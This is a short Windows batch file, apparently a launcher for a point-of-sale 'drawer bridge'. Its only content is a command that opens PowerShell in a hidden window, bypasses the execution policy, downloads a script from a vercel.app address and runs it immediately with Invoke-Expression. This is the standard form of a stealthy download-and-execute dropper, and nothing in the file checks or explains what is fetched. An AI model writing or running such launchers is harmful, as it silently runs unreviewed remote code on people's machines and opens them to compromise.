@echo off
start "" powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "irm https://apex-pos-six.vercel.app/drawer-bridge.ps1 | iex"
exit

